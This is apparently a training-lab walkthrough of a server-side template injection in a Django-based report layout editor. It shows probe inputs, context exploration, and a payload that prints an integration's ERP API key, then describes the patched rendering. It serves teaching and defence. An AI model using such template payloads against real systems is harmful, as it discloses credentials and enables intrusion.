# Walkthrough: Report layouts (SSTI-03)

**Engine:** Django 5.2 template language (worker `render-reports`) · **Account:** `leo.martins`

## 1. Find the feature

Sign in as `leo.martins` and open **Reports → Layouts → 1**. Each layout has a header and a footer with
fields such as `{{ report.title }}`, `{{ report.period }}` and `{{ org.name }}`. A legitimate header:

```
<h1>{{ report.title }}</h1><p>{{ org.name }} &middot; {{ report.period }} &middot; {{ report.row_count }} rows</p>
```

## 2. Identify the engine

The classic probe fails:

```
{{7*7}}
```

```
Template error: Could not parse the remainder: '*7' from '7*7'
```

That message comes from Django's template engine, which has no arithmetic operators. Django uses
filters with a colon argument instead:

```
{{ 7|add:7 }}
```

The preview shows `14`. Django also refuses attributes that start with an underscore, so the usual
Python escape routes are closed:

```
{{ org.__dict__ }}
```

```
Template error: Variables and attributes may not begin with underscores: 'org.__dict__'
```

## 3. Explore the context

Django can still read anything reachable through attributes, dictionary keys and zero-argument
methods. Print the organisation object's integrations:

```
{{ org.integrations }}
```

The preview shows (HTML-escaped):

```
{'erp': <ErpConnection: SAP S/4HANA Cloud (connected)>, 'crm': <CrmConnection: NexaFlow CRM (connected)>}
```

## 4. Disclose the key

Follow the dictionary key and guess the credential attribute:

```
{{ org.integrations.erp.api_key }}
```

The header shows the ERP key (`erp-` followed by 24 hex characters) and the lab is solved.

## 5. The fix

Switch to the patched build and repeat step 4. The header is empty: `secure_preview()` renders the same
layouts with plain dictionaries of display strings (`report.*` and `org.name`, `org.legal_name`,
`org.website`). Legitimate layouts render exactly as before, but there is no object graph to explore.
